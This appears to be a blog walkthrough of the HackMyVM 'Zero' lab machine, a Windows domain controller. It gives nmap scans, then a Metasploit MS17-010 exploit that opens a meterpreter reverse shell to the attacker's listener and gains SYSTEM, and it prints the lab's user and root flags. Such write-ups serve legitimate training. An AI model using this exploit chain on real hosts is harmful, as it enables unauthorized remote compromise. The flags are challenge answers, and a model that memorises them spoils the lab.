---
date: 2024-11-27T15:42:51+08:00
title : 'HackMyVM-Zero'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -p- 192.168.31.66 -o nmapscan/ports
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
49666/tcp open  unknown
49667/tcp open  unknown
49670/tcp open  unknown
49671/tcp open  unknown
49686/tcp open  unknown
49710/tcp open  unknown
MAC Address: 08:00:27:4C:6D:67 (Oracle VirtualBox virtual NIC)

$ nmap -sT -sV -O -sC -p 53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49666,49667,49670,49671,49686,49710 192.168.31.66 -o nmapscan/nmap_tcp
PORT      STATE SERVICE      VERSION
53/tcp    open  domain       Simple DNS Plus
88/tcp    open  kerberos-sec Microsoft Windows Kerberos (server time: 2024-11-28 00:17:42Z)
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
389/tcp   open  ldap         Microsoft Windows Active Directory LDAP (Domain: zero.hmv, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds Windows Server 2016 Standard Evaluation 14393 microsoft-ds (workgroup: ZERO)
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap         Microsoft Windows Active Directory LDAP (Domain: zero.hmv, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf       .NET Message Framing
49666/tcp open  msrpc        Microsoft Windows RPC
49667/tcp open  msrpc        Microsoft Windows RPC
49670/tcp open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
49671/tcp open  msrpc        Microsoft Windows RPC
49686/tcp open  msrpc        Microsoft Windows RPC
49710/tcp open  msrpc        Microsoft Windows RPC
MAC Address: 08:00:27:4C:6D:67 (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|phone|specialized
Running (JUST GUESSING): Microsoft Windows 2016|2012|2022|Phone|7 (97%)
OS CPE: cpe:/o:microsoft:windows_server_2016 cpe:/o:microsoft:windows_server_2012:r2 cpe:/o:microsoft:windows cpe:/o:microsoft:windows_7
Aggressive OS guesses: Microsoft Windows Server 2016 (97%), Microsoft Windows Server 2012 or Windows Server 2012 R2 (91%), Microsoft Windows Server 2022 (91%), Microsoft Windows Phone 7.5 or 8.0 (88%), Microsoft Windows Embedded Standard 7 (87%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
|_nbstat: NetBIOS name: DC01, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:4c:6d:67 (Oracle VirtualBox virtual NIC)
| smb-os-discovery:
|   OS: Windows Server 2016 Standard Evaluation 14393 (Windows Server 2016 Standard Evaluation 6.3)
|   Computer name: DC01
|   NetBIOS computer name: DC01\x00
|   Domain name: zero.hmv
|   Forest name: zero.hmv
|   FQDN: DC01.zero.hmv
|_  System time: 2024-11-27T16:18:34-08:00
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: required
| smb2-time:
|   date: 2024-11-28T00:18:34
|_  start_date: 2024-11-28T00:08:20
|_clock-skew: mean: 18h39m56s, deviation: 4h37m07s, median: 15h59m56s

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 97.84 seconds
```

445端口是IPC 服务的默认端口，正是因为IPC服务成为攻击目标，其依赖于远程服务器必须监听445/139端口，因

而445端口成为入侵对象。

```text
msf6 > use auxiliary/scanner/smb/smb_ms17_010
msf6 auxiliary(scanner/smb/smb_ms17_010) > set rhost 192.168.31.66
msf6 auxiliary(scanner/smb/smb_ms17_010) > exploit
[+] 192.168.31.66:445     - Host is likely VULNERABLE to MS17-010! - Windows Server 2016 Standard Evaluation 14393 x64 (64-bit)
[*] 192.168.31.66:445     - Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed

msf6 exploit(windows/smb/ms17_010_psexec) > set lport 12345
msf6 exploit(windows/smb/ms17_010_psexec) > set payload windows/x64/meterpreter/reverse_tcp
msf6 exploit(windows/smb/ms17_010_psexec) > set smbdomain zero.hmv
msf6 exploit(windows/smb/ms17_010_psexec) > set target 2
msf6 exploit(windows/smb/ms17_010_psexec) > show options

Module options (exploit/windows/smb/ms17_010_psexec):

   Name                  Current Setting                  Required  Description
   ----                  ---------------                  --------  -----------
   DBGTRACE              false                            yes       Show extra debug trace info
   LEAKATTEMPTS          99                               yes       How many times to try to leak transaction
   NAMEDPIPE                                              no        A named pipe that can be connected to (leave blank for a
                                                                    uto)
   NAMED_PIPES           /usr/share/metasploit-framework  yes       List of named pipes to check
                         /data/wordlists/named_pipes.txt
   RHOSTS                192.168.31.66                    yes       The target host(s), see https://docs.metasploit.com/docs
                                                                    /using-metasploit/basics/using-metasploit.html
   RPORT                 445                              yes       The Target port (TCP)
   SERVICE_DESCRIPTION                                    no        Service description to be used on target for pretty list
                                                                    ing
   SERVICE_DISPLAY_NAME                                   no        The service display name
   SERVICE_NAME                                           no        The service name
   SHARE                 ADMIN$                           yes       The share to connect to, can be an admin share (ADMIN$,C
                                                                    $,...) or a normal read/write folder share
   SMBDomain             zero.hmv                         no        The Windows domain to use for authentication
   SMBPass                                                no        The password for the specified username
   SMBUser                                                no        The username to authenticate as


Payload options (windows/x64/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  thread           yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST     192.168.31.240   yes       The listen address (an interface may be specified)
   LPORT     12345            yes       The listen port


Exploit target:

   Id  Name
   --  ----
   2   Native upload

msf6 exploit(windows/smb/ms17_010_psexec) > exploit

[*] Started reverse TCP handler on 192.168.31.240:12345
[*] 192.168.31.66:445 - Target OS: Windows Server 2016 Standard Evaluation 14393
[*] 192.168.31.66:445 - Built a write-what-where primitive...
[+] 192.168.31.66:445 - Overwrite complete... SYSTEM session obtained!
[*] 192.168.31.66:445 - Uploading payload... OHArMFUW.exe
[*] 192.168.31.66:445 - Created \OHArMFUW.exe...
[+] 192.168.31.66:445 - Service started successfully...
[*] 192.168.31.66:445 - Deleting \OHArMFUW.exe...
[*] Sending stage (203846 bytes) to 192.168.31.66
[*] Meterpreter session 1 opened (192.168.31.240:12345 -> 192.168.31.66:49782) at 2024-11-27 03:53:01 -0500

meterpreter >

meterpreter > shell
Process 2492 created.
Channel 1 created.
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
nt authority\system

c:\Users\ruycr4ft\Desktop>type user.txt
type user.txt
HMV{D0nt_r3us3_p4$$w0rd5!}

c:\Users\Administrator\Desktop>type root.txt
type root.txt
HMV{Z3r0_l0g0n_!s_Pr3tty_D4ng3r0u$}
```
